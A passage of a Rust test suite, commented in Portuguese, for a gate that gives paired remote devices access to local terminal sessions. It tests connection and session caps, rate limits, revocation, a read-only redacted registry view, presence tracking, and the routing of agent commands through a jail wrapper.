    assert_eq!(join(h), End::Hello);
}

#[test]
fn live_connections_are_capped_per_device() {
    let d = FakeDaemon::start();
    let limits = Limits {
        max_per_device: 1,
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let (mut first, h1) = dial(&r);
    first.hello();
    let (_second, h2) = dial(&r);
    assert_eq!(join(h2), End::Admit("too_many".into()));
    drop(first);
    assert_eq!(join(h1), End::Dropped);
}

#[test]
fn a_frame_above_the_cap_closes_without_reaching_the_daemon() {
    let d = FakeDaemon::start();
    let limits = Limits {
        max_body: 1024,
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let (mut p, h) = dial(&r);
    p.hello();
    p.send(Request::List { seq: 1 });
    assert!(matches!(p.recv(), Some(Reply::Ptys { .. })));
    p.send_body(Request::Write { seq: 2, id: GRID }, vec![b'x'; 4096]);
    peer_sees_end(&mut p);
    assert_eq!(join(h), End::Dropped);
    assert!(!d.seen().iter().any(|r| matches!(r, Request::Write { .. })));
}

#[test]
fn disabled_flag_builds_nothing() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let untouched = tmp();
    let cfg = Config {
        key: Arc::new(DeviceKey::generate().unwrap()),
        pairings: r.pairings.clone(),
        daemon: d.dial(),
        account: RemotePasswd {
            user: "dev".into(),
            home: "/home/dev".into(),
            shell: "/bin/sh".into(),
        },
        hooks: Arc::new(|| Err("x".into())),
        agent: Arc::new(|| Err("x".into())),
        limits: Limits::default(),
        pid_salt: [3; 16],
        base: untouched.path().to_path_buf(),
        registry: Arc::new(|| panic!("registro com a flag desligada")),
    };
    assert_eq!(Gate::new(false, cfg).err().as_deref(), Some("disabled"));
    assert!(!untouched.path().join("tailnet").exists(), "nada em disco");
}

/// Sem guarda-corpo, não há sessão: o daemon não recebe o spawn.
#[test]
fn no_hooks_no_session() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let gate = Gate::new(
        true,
        Config {
            key: Arc::new(DeviceKey::generate().unwrap()),
            pairings: r.pairings.clone(),
            daemon: d.dial(),
            account: RemotePasswd {
                user: "dev".into(),
                home: "/home/dev".into(),
                shell: "/bin/sh".into(),
            },
            hooks: Arc::new(|| Err("sem pasta".into())),
            agent: Arc::new(|| Err("sem pasta".into())),
            limits: Limits::default(),
            pid_salt: [3; 16],
            base: r._base.path().to_path_buf(),
            registry: Arc::new(|| false),
        },
    )
    .unwrap();
    let r = Rig {
        server: {
            // A chave pública do portão novo vem do `Config`; pareado já está.
            gate.cfg.key.public()
        },
        gate,
        ..r
    };
    r.gate.set_node(&NodeState::Running { me: me() });
    let (mut p, h) = dial(&r);
    p.hello();
    assert_eq!(
        p.new_session(Uuid::new_v4()),
        Some(Reply::Error {
            seq: 1,
            message: SPAWN_REFUSED.into()
        })
    );
    assert!(!d.seen().iter().any(|r| matches!(r, Request::Spawn { .. })));
    drop(p);
    let _ = join(h);
}

// --- gate do T5 ---------------------------------------------------------------

fn spawned_env(d: &FakeDaemon, id: Uuid) -> Vec<(String, String)> {
    d.seen()
        .into_iter()
        .find_map(|r| match r {
            Request::Spawn { id: got, env, .. } if got == id => Some(env),
            _ => None,
        })
        .expect("o spawn chegou ao daemon")
}

/// Paridade com o R2 (pergunta 6): a sessão aberta pelo portão leva o que o
/// shim do agente precisa, e o rc integrado de verdade (bash), com esse env,
/// liga a função `claude`, põe a pasta do agente na frente do `PATH` e o
/// `claude`/`codex` digitado chega ao `tyba-ptyd _jail`/`_codex` (o que põe
/// o hook do guarda-corpo por texto; provado no `tyba-ptyd`).
#[test]
fn a_session_opened_through_the_gate_carries_the_agent_shim_like_r2() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.hello();
    let id = Uuid::new_v4();
    assert!(matches!(p.new_session(id), Some(Reply::Spawned { .. })));
    let env = spawned_env(&d, id);
    let get = |k: &str| env.iter().find(|(a, _)| a == k).map(|(_, v)| v.as_str());
    let agent = fake_agent(r._base.path());
    assert_eq!(get("TYBA_BIN"), agent.bin.to_str());
    assert_eq!(get("TYBA_WRAPPER_DIR"), agent.wrapper_dir.to_str());
    assert_eq!(get("TYBA_PTYD_SOCKET"), agent.socket.to_str());
    assert_eq!(get("TYBA_AGENT_SHIM"), None, "o shim vai ligado");
    drop(p);
    assert_eq!(join(h), End::Dropped);

    let rc = r._base.path().join("rc.sh");
    std::fs::write(&rc, crate::session::TYBA_BASH_RC).unwrap();
    let script = format!(
        "source {}\necho \"PATH=$PATH\"\necho \"TYPE=$(type -t claude || echo nenhum)\"\n\
         claude a b\ncommand claude c\ncommand codex d\n",
        rc.display()
    );
    let mut cmd = Command::new("bash");
    cmd.args(["--norc", "--noprofile", "-i"])
        .env_clear()
        .envs(env.iter().map(|(k, v)| (k.as_str(), v.as_str())))
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null());
    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            eprintln!("sem bash: parte do rc pulada");
            return;
        }
        Err(e) => panic!("bash: {e}"),
    };
    child
        .stdin
        .take()
        .unwrap()
        .write_all(script.as_bytes())
        .unwrap();
    let out = child.wait_with_output().unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    let wrapper = get("TYBA_WRAPPER_DIR").unwrap();
    let path = get("PATH").unwrap();
    assert!(text.contains(&format!("PATH={wrapper}:{path}\n")), "{text}");
    assert!(text.contains("TYPE=function\n"), "{text}");
    assert!(text.contains("PTYD _jail -- a b\n"), "{text}");
    assert!(text.contains("PTYD _jail -- c\n"), "{text}");
    assert!(text.contains("PTYD _codex -- d\n"), "{text}");
}

/// Sem a pasta do agente, não há sessão (como sem o `pre-push`).
#[test]
fn no_agent_dir_no_session() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let hooks_dir = r._base.path().join("git-hooks");
    let gate = Gate::new(
        true,
        Config {
            key: Arc::new(DeviceKey::generate().unwrap()),
            pairings: r.pairings.clone(),
            daemon: d.dial(),
            account: RemotePasswd {
                user: "dev".into(),
                home: r.home.path().to_str().unwrap().into(),
                shell: "/bin/sh".into(),
            },
            hooks: Arc::new(move || {
                crate::agent::git_hooks::ensure_hooks(&hooks_dir).map_err(|e| e.to_string())?;
                Ok(hooks_dir.clone())
            }),
            // Uma pasta fora do padrão das de agente: o shim se chamaria.
            agent: Arc::new(|| {
                Ok(LocalAgent {
                    bin: "/opt/tyba-ptyd".into(),
                    wrapper_dir: "/opt/agent".into(),
                    socket: "/run/ptyd.sock".into(),
                })
            }),
            limits: Limits::default(),
            pid_salt: [3; 16],
            base: r._base.path().to_path_buf(),
            registry: Arc::new(|| false),
        },
    )
    .unwrap();
    let r = Rig {
        server: gate.cfg.key.public(),
        gate,
        ..r
    };
    r.gate.set_node(&NodeState::Running { me: me() });
    let (mut p, h) = dial(&r);
    p.hello();
    assert_eq!(
        p.new_session(Uuid::new_v4()),
        Some(Reply::Error {
            seq: 1,
            message: SPAWN_REFUSED.into()
        })
    );
    assert!(!d.seen().iter().any(|r| matches!(r, Request::Spawn { .. })));
    assert!(r.gate.sessions().is_empty());
    drop(p);
    let _ = join(h);
}

fn killed(d: &FakeDaemon) -> Vec<Uuid> {
    let mut ids: Vec<Uuid> = d
        .seen()
        .into_iter()
        .filter_map(|r| match r {
            Request::Kill { id, .. } => Some(id),
            _ => None,
        })
        .collect();
    ids.sort();
    ids
}

/// Duas sessões abertas pelo par, e a da grade que ele só viu no `List`.
fn open_two(r: &Rig, p: &mut Peer) -> Vec<Uuid> {
    p.hello();
    let seq = p.seq();
    p.send(Request::List { seq });
    assert!(matches!(p.recv(), Some(Reply::Ptys { .. })));
    let mut ids = vec![Uuid::new_v4(), Uuid::new_v4()];
    for id in &ids {
        assert!(matches!(p.new_session(*id), Some(Reply::Spawned { .. })));
    }
    ids.sort();
    let key = r.peer_key.public();
    let mut open = r.gate.sessions();
    open.sort_by_key(|(id, _)| *id);
    assert_eq!(open, ids.iter().map(|id| (*id, key)).collect::<Vec<_>>());
    ids
}

/// Revogar mata no daemon as sessões que o aparelho abriu (e só elas: a da
/// grade fica), além de derrubar a ponte.
#[test]
fn revocation_kills_the_sessions_the_device_opened() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    let ids = open_two(&r, &mut p);
    assert!(killed(&d).is_empty());
    assert_eq!(r.gate.revoke(&r.peer_key.public()), Ok(true));
    peer_sees_end(&mut p);
    assert_eq!(join(h), End::Revoked);
    assert_eq!(killed(&d), ids, "nem GRID nem ORBIT");
    assert!(r.gate.sessions().is_empty());
}

#[test]
fn logout_kills_every_session_the_gate_opened() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    let ids = open_two(&r, &mut p);
    r.gate.logout().unwrap();
    peer_sees_end(&mut p);
    assert_eq!(join(h), End::Revoked);
    assert_eq!(killed(&d), ids);
    assert!(r.gate.sessions().is_empty());
}

/// A troca de nó (decisão 8) derruba as conexões e mata as sessões, como o
/// logout.
#[test]
fn a_new_node_kills_every_session_the_gate_opened() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    let ids = open_two(&r, &mut p);
    let mut other = me();
    other.stable_node_id = Some("nNEWSELF".into());
    r.gate.set_node(&NodeState::Running { me: other });
    peer_sees_end(&mut p);
    assert_eq!(join(h), End::Revoked);
    assert_eq!(killed(&d), ids);
}

/// Um nó (pareado ou não) não ocupa todas as vagas de handshake: o teto por
/// nó recusa o terceiro dele, e outro nó ainda entra.
#[test]
fn one_node_cannot_take_every_handshake_slot() {
    let d = FakeDaemon::start();
    let limits = Limits {
        handshake_timeout: Duration::from_millis(300),
        max_handshaking: 16,
        max_handshaking_per_node: 2,
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let quiet = |node: &str| {
        let (ours, theirs) = UnixStream::pair().unwrap();
        r.gate
            .incoming(whois(node, OWNER), OwnedFd::from(theirs))
            .map(|h| (ours, h))
    };
    let a = quiet("nSTRANGER").unwrap();
    let b = quiet("nSTRANGER").unwrap();
    assert_eq!(quiet("nSTRANGER").err(), Some(Refused::Busy));
    let c = quiet(PEER_NODE).expect("outro nó tem vaga");
    for (_ours, h) in [a, b, c] {
        assert!(matches!(join(h), End::Handshake(_)));
    }
    // As vagas voltaram.
    let (_ours, h) = quiet("nSTRANGER").unwrap();
    assert!(matches!(join(h), End::Handshake(_)));
}

/// O `Spawn` além do teto de sessões do aparelho é recusado sem chegar ao
/// daemon; uma sessão que acabou libera a vaga (o daemon diz quais vivem).
#[test]
fn sessions_opened_through_the_gate_are_capped() {
    let d = FakeDaemon::start();
    let limits = Limits {
        max_sessions_per_device: 2,
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let (mut p, h) = dial(&r);
    let ids = open_two(&r, &mut p);
    let spawns = |d: &FakeDaemon| {
        d.seen()
            .iter()
            .filter(|r| matches!(r, Request::Spawn { .. }))
            .count()
    };
    let third = Uuid::new_v4();
    let seq = p.seq + 1;
    assert_eq!(
        p.new_session(third),
        Some(Reply::Error {
            seq,
            message: SESSIONS_FULL.into()
        })
    );
    assert_eq!(spawns(&d), 2, "o terceiro não chegou ao daemon");
    // O par mata uma das suas; a vaga volta.
    let seq = p.seq();
    p.send(Request::Kill { seq, id: ids[0] });
    assert_eq!(p.recv(), Some(Reply::Ok { seq }));
    assert!(matches!(p.new_session(third), Some(Reply::Spawned { .. })));
    assert_eq!(spawns(&d), 3);
    drop(p);
    assert_eq!(join(h), End::Dropped);
}

/// O app que serve reiniciou: outro portão, com a mesma chave, a mesma
/// pasta e os mesmos pareamentos, ligado ao nó `Running`.
fn regate(r: &Rig, daemon: DaemonDial, limits: Limits) -> Arc<Gate> {
    let hooks_dir = r._base.path().join("git-hooks");
    let agent = fake_agent(r._base.path());
    let gate = Gate::new(
        true,
        Config {
            key: r.key.clone(),
            pairings: r.pairings.clone(),
            daemon,
            account: RemotePasswd {
                user: "dev".into(),
                home: r.home.path().to_str().unwrap().into(),
                shell: "/bin/sh".into(),
            },
            hooks: Arc::new(move || {
                crate::agent::git_hooks::ensure_hooks(&hooks_dir).map_err(|e| e.to_string())?;
                Ok(hooks_dir.clone())
            }),
            agent: Arc::new(move || Ok(agent.clone())),
            limits,
            pid_salt: [3; 16],
            base: r._base.path().to_path_buf(),
            registry: Arc::new(|| false),
        },
    )
    .unwrap();
    gate.set_node(&NodeState::Running { me: me() });
    gate
}

/// Gate do T6a: o app que serve reinicia (portão novo, o mesmo daemon e a
/// mesma pasta). O mapa id → aparelho volta do disco, conferido contra o
/// `List` (a que morreu enquanto isso sai); as de antes contam no teto do
/// aparelho, seguem em `sessions()` e morrem no logout.
#[test]
fn a_restarted_gate_still_knows_whose_sessions_they_are() {
    let d = FakeDaemon::start();
    let limits = Limits {
        max_sessions_per_device: 2,
        ..Limits::default()
    };
    let mut r = rig_with(d.dial(), limits.clone());
    let (mut p, h) = dial(&r);
    let ids = open_two(&r, &mut p);
    // Uma das duas morre (o processo saiu): o daemon não a lista mais.
    let (alive, dead) = (ids[0], ids[1]);
    let seq = p.seq();
    p.send(Request::Kill { seq, id: dead });
    assert_eq!(p.recv(), Some(Reply::Ok { seq }));
    drop(p);
    assert_eq!(join(h), End::Dropped);

    r.gate = regate(&r, d.dial(), limits);
    let key = r.peer_key.public();
    assert_eq!(
        r.gate.sessions(),
        vec![(alive, key)],
        "a morta saiu no List"
    );

    // O teto do aparelho (2) conta a de antes: cabe só mais uma.
    let (mut p, h) = dial(&r);
    p.hello();
    let next = Uuid::new_v4();
    assert!(matches!(p.new_session(next), Some(Reply::Spawned { .. })));
    let seq = p.seq + 1;
    assert_eq!(
        p.new_session(Uuid::new_v4()),
        Some(Reply::Error {
            seq,
            message: SESSIONS_FULL.into()
        })
    );

    // O logout mata a de antes e a nova.
    let before = killed(&d);
    r.gate.logout().unwrap();
    peer_sees_end(&mut p);
    assert_eq!(join(h), End::Revoked);
    let after = killed(&d);
    assert_eq!(after.len(), before.len() + 2, "{after:?}");
    assert!(after.contains(&alive) && after.contains(&next));
    assert!(r.gate.sessions().is_empty());
}

// --- o registro (S6) ---------------------------------------------------------

fn is_registry(r: &Request) -> bool {
    matches!(
        r,
        Request::RegistryGet { .. }
            | Request::RegistryChange { .. }
            | Request::RegistryReplace { .. }
            | Request::RegistryWatch { .. }
    )
}

/// S6: o par lê o registro só quando o app deixa (boot pronto, layout no
/// daemon), e lê a visão dele: só a grade, rótulos redigidos, sem pasta,
/// cor, grupo nem tela. Mudar, trocar e se inscrever são recusados sem
/// chegar ao daemon.
#[test]
fn the_registry_is_read_only_and_served_only_when_the_app_allows() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.hello();

    // O app não deixa (boot em curso, layout fora do daemon): recusado, e o
    // daemon nem é perguntado.
    p.send(Request::RegistryGet { seq: 1 });
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 1,
            message: registry::REGISTRY_OFF.into()
        })
    );
    assert!(!d.seen().iter().any(is_registry));

    r.serve_registry.store(true, Ordering::SeqCst);
    // `seq` do par diferente do da leitura própria do portão (2): o daemon
    // ver o 2, e nunca o 20, prova que a leitura não foi encaminhada.
    p.send(Request::RegistryGet { seq: 20 });
    let f = p.recv_frame().expect("resposta");
    let Reply::Registry { seq: 20, version } = f.header else {
        panic!("{:?}", f.header)
    };
    assert_eq!(version.generation, 3);
    let view: tyba_registry::Layout = serde_json::from_slice(&f.body).unwrap();
    let s = &view.sessions[0];
    assert_eq!(s.tabs.len(), 2, "a aba do Orbit saiu");
    assert_eq!(s.tabs[0].ptys(), vec![GRID]);
    assert_eq!(s.tabs[1].view.as_deref(), Some("files"));
    let text = String::from_utf8(f.body).unwrap();
    for leak in [
        FAKE_KEY,
        "secret-project",
        "client-acme",
        "#ff0000",
        ".env",
        &ORBIT.to_string(),
    ] {
        assert!(!text.contains(leak), "{leak} saiu: {text}");
    }

    // Só leitura: nada de mudar, trocar ou se inscrever.
    p.send(Request::RegistryChange {
        seq: 3,
        change: tyba_registry::Change::BackTab,
        expect: None,
    });
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 3,
            message: filter::READ_ONLY.into()
        })
    );
    p.send(Request::RegistryReplace {
        seq: 4,
        expect: None,
        migrate: true,
    });
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 4,
            message: filter::READ_ONLY.into()
        })
    );
    let body = serde_json::to_vec(&tyba_registry::Layout::default()).unwrap();
    p.send_body(
        Request::RegistryReplace {
            seq: 5,
            expect: None,
            migrate: false,
        },
        body,
    );
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 5,
            message: filter::OUTSIDE.into()
        })
    );
    p.send(Request::RegistryWatch { seq: 6 });
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 6,
            message: filter::OUTSIDE.into()
        })
    );
    // O daemon só viu a leitura própria do portão (seq 2, a do
    // `read_registry`), nunca a do par (20) nem uma escrita.
    let seen: Vec<_> = d.seen().into_iter().filter(is_registry).collect();
    assert_eq!(seen, vec![Request::RegistryGet { seq: 2 }], "{seen:?}");
    drop(p);
    assert_eq!(join(h), End::Dropped);
}

/// O daemon que não serve o registro (ou que não responde) vira uma recusa
/// fixa, sem texto do daemon.
#[test]
fn a_daemon_without_registry_is_a_fixed_refusal() {
    // O daemon falso que fecha a conexão ao ver o pedido do registro.
    let dir = tmp();
    let path = dir.path().join("n.sock");
    let listener = UnixListener::bind(&path).unwrap();
    std::thread::spawn(move || {
        for conn in listener.incoming() {
            let Ok(conn) = conn else { return };
            std::thread::spawn(move || {
                let mut out = conn.try_clone().unwrap();
                let mut input = BufReader::new(conn);
                while let Ok(Some(f)) = read_frame::<Request>(&mut input) {
                    let reply = match f.header {
                        Request::Hello { v } => Reply::HelloOk { v, pid: 1 },
                        Request::List { seq } => Reply::Ptys {
                            seq,
                            ptys: listed(),
                        },
                        Request::RegistryGet { seq } => Reply::Error {
                            seq,
                            message: "/home/dev/.local/share/x: sem registro".into(),
                        },
                        _ => continue,
                    };
                    if write_frame(&mut out, &Frame::new(reply)).is_err() {
                        return;
                    }
                }
            });
        }
    });
    let r = rig(Arc::new(move || UnixStream::connect(&path)));
    r.serve_registry.store(true, Ordering::SeqCst);
    let (mut p, h) = dial(&r);
    p.hello();
    p.send(Request::RegistryGet { seq: 1 });
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 1,
            message: registry::REGISTRY_FAILED.into()
        })
    );
    drop(p);
    assert_eq!(join(h), End::Dropped);
}

// --- quem está aqui (T7b) ------------------------------------------------------

/// "Aparelho X nesta sessão": o `Attached` que chega ao par põe o aparelho
/// na sessão (com aviso de entrada só na primeira), o `Detach` o tira, o fim
/// da ponte também. Vale para a sessão da grade que ele só abriu para ver.
#[test]
fn presence_follows_attach_detach_and_the_end_of_the_bridge() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let entered: Arc<Mutex<Vec<(PublicKey, Uuid)>>> = Arc::default();
    let seen = entered.clone();
    r.gate
        .on_enter(Some(Arc::new(move |k, id| lock(&seen).push((k, id)))));
    let (mut p, h) = dial(&r);
    p.hello();
    p.send(Request::List { seq: 1 });
    assert!(matches!(p.recv(), Some(Reply::Ptys { .. })));
    assert!(r.gate.presence().is_empty());

    p.send(Request::Attach {
        seq: 2,
        id: GRID,
        relay: false,
    });
    assert!(matches!(p.recv(), Some(Reply::Attached { .. })));
    let here = r.gate.presence();
    assert_eq!(here.len(), 1);
    assert_eq!(
        (here[0].session, here[0].device),
        (GRID, r.peer_key.public())
    );
    assert_eq!(*lock(&entered), vec![(r.peer_key.public(), GRID)]);
    // A sessão da grade não é dele: a revogação não a mataria.
    assert!(r.gate.sessions().is_empty());

    // Uma segunda conexão do mesmo aparelho na mesma sessão: um só "aqui",
    // nenhum aviso a mais.
    let (mut q, hq) = dial(&r);
    q.hello();
    q.send(Request::List { seq: 1 });
    assert!(matches!(q.recv(), Some(Reply::Ptys { .. })));
    q.send(Request::Attach {
        seq: 2,
        id: GRID,
        relay: false,
    });
    assert!(matches!(q.recv(), Some(Reply::Attached { .. })));
    assert_eq!(r.gate.presence().len(), 1);
    assert_eq!(lock(&entered).len(), 1);

    p.send(Request::Detach {
        seq: 3,
        id: GRID,
        processed: None,
    });
    assert_eq!(p.recv(), Some(Reply::Ok { seq: 3 }));
    assert_eq!(r.gate.presence().len(), 1, "a outra conexão segue nela");
    q.sock.shutdown(Shutdown::Both).unwrap();
    assert_eq!(join(hq), End::Dropped);
    assert!(r.gate.presence().is_empty(), "a ponte acabou");
    p.sock.shutdown(Shutdown::Both).unwrap();
    join(h);
}

/// "Derrubar" (escolha 24) fecha as conexões do aparelho e deixa as sessões
/// que ele abriu: seguem dele (a revogação ainda as mata).
#[test]
fn drop_device_disconnects_and_keeps_the_sessions() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.hello();
    let id = Uuid::new_v4();
    assert!(matches!(p.new_session(id), Some(Reply::Spawned { .. })));
    p.send(Request::Attach {
        seq: 9,
        id,
        relay: false,
    });
    assert!(matches!(p.recv(), Some(Reply::Attached { .. })));
    assert_eq!(r.gate.presence().len(), 1);
    r.gate.drop_device(&r.peer_key.public());
    // O motivo chega antes do fim (gate do T7b, C1): o cliente não religa.
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 0,
            message: crate::daemon::client::DROPPED_BY_OWNER.into(),
        })
    );
    // O fechador do `admit` é o mesmo da revogação: o fim diz isso.
    assert_eq!(join(h), End::Revoked);
    assert!(r.gate.presence().is_empty(), "saiu de todas");
    assert!(!d.seen().iter().any(|q| matches!(q, Request::Kill { .. })));
    assert_eq!(r.gate.sessions(), vec![(id, r.peer_key.public())]);
    assert_eq!(r.pairings.list().len(), 1, "segue pareado");
    let _ = r.gate.revoke(&r.peer_key.public());
    assert!(d
        .seen()
        .iter()
        .any(|q| matches!(q, Request::Kill { id: k, .. } if *k == id)));
}

/// O nome das sessões vem do `List` do daemon, limpo (bidi fora) e
/// redigido; sem daemon, nenhum.
#[test]
fn labels_come_from_the_daemon_clean() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    assert!(
        r.gate.labels(&[GRID]).is_empty(),
        "o rótulo com bidi da grade não sai"
    );
    let (mut p, h) = dial(&r);
    p.hello();
    let id = Uuid::new_v4();
    assert!(matches!(p.new_session(id), Some(Reply::Spawned { .. })));
    p.sock.shutdown(Shutdown::Both).unwrap();
    join(h);
    // O falso não guarda o nome do `Spawn`: nenhum.
    assert_eq!(r.gate.labels(&[id]).get(&id), None);
    let none = rig(Arc::new(|| Err(std::io::ErrorKind::NotFound.into())));
    assert!(none.gate.labels(&[GRID]).is_empty());
}

/// Gate do T7b, S2: digitar, redimensionar ou matar sem `Attach` também é
/// estar na sessão; sai no fim da ponte. A revogação não manda o aviso de
/// "Derrubar" (o par não volta de jeito nenhum).
#[test]
fn writing_without_attach_counts_as_here() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let entered: Arc<Mutex<Vec<(PublicKey, Uuid)>>> = Arc::default();
    let seen = entered.clone();
    r.gate
        .on_enter(Some(Arc::new(move |k, id| lock(&seen).push((k, id)))));
    let (mut p, h) = dial(&r);
    p.hello();
    p.send(Request::List { seq: 1 });
    assert!(matches!(p.recv(), Some(Reply::Ptys { .. })));
    p.send_body(Request::Write { seq: 2, id: GRID }, b"ls\n".to_vec());
    assert_eq!(p.recv(), Some(Reply::Ok { seq: 2 }));
    let here = r.gate.presence();
    assert_eq!(here.len(), 1);
    assert_eq!(
        (here[0].session, here[0].device),
        (GRID, r.peer_key.public())
    );
    assert_eq!(*lock(&entered), vec![(r.peer_key.public(), GRID)]);
    // De novo na mesma sessão: nenhum aviso a mais.
    p.send(Request::Resize {
        seq: 3,
        id: GRID,
        cols: 100,
        rows: 30,
    });
    let _ = p.recv();
    assert_eq!(lock(&entered).len(), 1);
    let _ = r.gate.revoke(&r.peer_key.public());
    assert!(
        !matches!(p.recv(), Some(Reply::Error { seq: 0, .. })),
        "revogar não diz \"derrubado\""
    );
    join(h);
    assert!(r.gate.presence().is_empty(), "a ponte acabou");
}

// --- T8: tetos por aparelho ----------------------------------------------------

/// T8: o portão inteiro (pontes vivas e leituras próprias) cabe com folga
/// nas conexões do `tyba-ptyd` local, que o app daqui também usa; um
/// aparelho sozinho fica com uma fração delas.
#[test]
fn the_gate_leaves_most_daemon_connections_to_this_app() {
    let l = Limits::default();
    let daemon = tyba_ptyd::server::MAX_CONNECTIONS;
    // + 3: a poda, o `kill` e os nomes da tela, um de cada por vez.
    assert!(l.max_total + l.max_reads + 3 <= daemon / 2, "{l:?}");
    assert!(
        l.max_per_device + l.max_reads_per_device <= daemon / 4,
        "{l:?}"
    );
    assert!(l.max_per_device < l.max_total);
}

/// T8: a taxa de leituras deixa passar o uso real (4 `events -S` relendo a
/// cada 2 s, por 10 minutos, mais um `ls -S` a cada 10 s) e recusa a
/// rajada.
#[test]
fn the_read_rate_lets_four_event_streams_through_and_stops_a_flood() {
    let l = Limits::default();
    let rate = RateLimit::new(l.read_rate, l.global_read_rate);
    let t0 = Instant::now();
    for tick in 0..300u64 {
        let now = t0 + Duration::from_secs(tick * 2);
        for _ in 0..4 {
            assert!(rate.take("dev", now), "events no tick {tick}");
        }
        if tick % 5 == 0 {
            assert!(rate.take("dev", now), "ls no tick {tick}");
        }
    }
    let flood = RateLimit::new(l.read_rate, l.global_read_rate);
    let passed = (0..1000).filter(|_| flood.take("dev", t0)).count();
    assert_eq!(passed, l.read_rate.burst as usize);
}

/// Gate do T8b, S4: a taxa global deixa 4 aparelhos, cada um com 4
/// `events -S` e um `ls -S` a cada 10 s, passarem juntos por 10 minutos.
#[test]
fn the_global_read_rate_lets_four_devices_through() {
    let l = Limits::default();
    let rate = RateLimit::new(l.read_rate, l.global_read_rate);
    let t0 = Instant::now();
    for tick in 0..300u64 {
        let now = t0 + Duration::from_secs(tick * 2);
        for dev in ["d1", "d2", "d3", "d4"] {
            for _ in 0..4 {
                assert!(rate.take(dev, now), "{dev} no tick {tick}");
            }
            if tick % 5 == 0 {
                assert!(rate.take(dev, now), "ls de {dev} no tick {tick}");
            }
        }
    }
}

/// T8: as leituras próprias do daemon que um aparelho dispara têm vagas por
/// aparelho e no total; a vaga volta no `drop`.
#[test]
fn side_reads_are_capped_per_device_and_in_total() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let a = r.peer_key.public();
    let lim = Limits::default();
    let mine: Vec<_> = (0..lim.max_reads_per_device)
        .map(|_| r.gate.side_read(&a).expect("vaga"))
        .collect();
    assert!(r.gate.side_read(&a).is_none(), "teto do aparelho");
    // Os outros aparelhos enchem o resto do total.
    let others: Vec<_> = (0..lim.max_reads / lim.max_reads_per_device - 1)
        .map(|_| DeviceKey::generate().unwrap().public())
        .collect();
    let theirs: Vec<_> = others
        .iter()
        .flat_map(|o| (0..lim.max_reads_per_device).map(move |_| o))
        .map(|o| r.gate.side_read(o).expect("vaga"))
        .collect();
    assert_eq!(theirs.len() + mine.len(), lim.max_reads);
    let c = DeviceKey::generate().unwrap().public();
    assert!(r.gate.side_read(&c).is_none(), "teto do total");
    drop(theirs);
    assert!(r.gate.side_read(&c).is_some());
    drop(mine);
    assert!(r.gate.side_read(&a).is_some());
}

/// T8 (adiado da S6a): o `RegistryGet` acima da taxa do aparelho é recusado
/// sem abrir conexão com o daemon.
#[test]
fn registry_reads_above_the_rate_never_reach_the_daemon() {
    let d = FakeDaemon::start();
    let limits = Limits {
        read_rate: Rate {
            burst: 3.0,
            per_sec: 0.001,
        },
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    r.serve_registry.store(true, Ordering::SeqCst);
    let (mut p, h) = dial(&r);
    p.hello();
    for seq in 1..=3 {
        p.send(Request::RegistryGet { seq });
        assert!(
            matches!(p.recv(), Some(Reply::Registry { .. })),
            "dentro da taxa"
        );
    }
    let dials = d.dials.load(Ordering::SeqCst);
    for seq in 4..=20 {
        p.send(Request::RegistryGet { seq });
        assert_eq!(
            p.recv(),
            Some(Reply::Error {
                seq,
                message: registry::REGISTRY_BUSY.into()
            })
        );
    }
    assert_eq!(
        d.dials.load(Ordering::SeqCst),
        dials,
        "nenhuma conexão nova"
    );
    p.sock.shutdown(Shutdown::Both).unwrap();
    join(h);
}

/// T8: `Spawn` no teto de sessões em laço não vira um `List` por pedido: a
/// poda conta na mesma taxa das leituras.
#[test]
fn a_spawn_loop_at_the_session_cap_does_not_reread_the_daemon_each_time() {
    let d = FakeDaemon::start();
    let limits = Limits {
        max_sessions_per_device: 1,
        read_rate: Rate {
            burst: 2.0,
            per_sec: 0.001,
        },
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let (mut p, h) = dial(&r);
    p.hello();
    assert!(matches!(
        p.new_session(Uuid::new_v4()),
        Some(Reply::Spawned { .. })
    ));
    let lists = |d: &FakeDaemon| {
        d.seen()
            .iter()
            .filter(|r| matches!(r, Request::List { .. }))
            .count()
    };
    let before = lists(&d);
    for _ in 0..20 {
        assert_eq!(
            p.new_session(Uuid::new_v4()),
            Some(Reply::Error {
                seq: p.seq,
                message: SESSIONS_FULL.into()
            })
        );
    }
    assert_eq!(lists(&d) - before, 2, "só as da taxa");
    p.sock.shutdown(Shutdown::Both).unwrap();
    join(h);
}

/// T8: o laço `Attach`/`Detach` na mesma sessão dá um aviso "X entrou" só
/// (por [`Limits::enter_every`]); passado o intervalo, a volta avisa de novo.
#[test]
fn an_attach_detach_loop_gives_one_enter_notice() {
    let d = FakeDaemon::start();
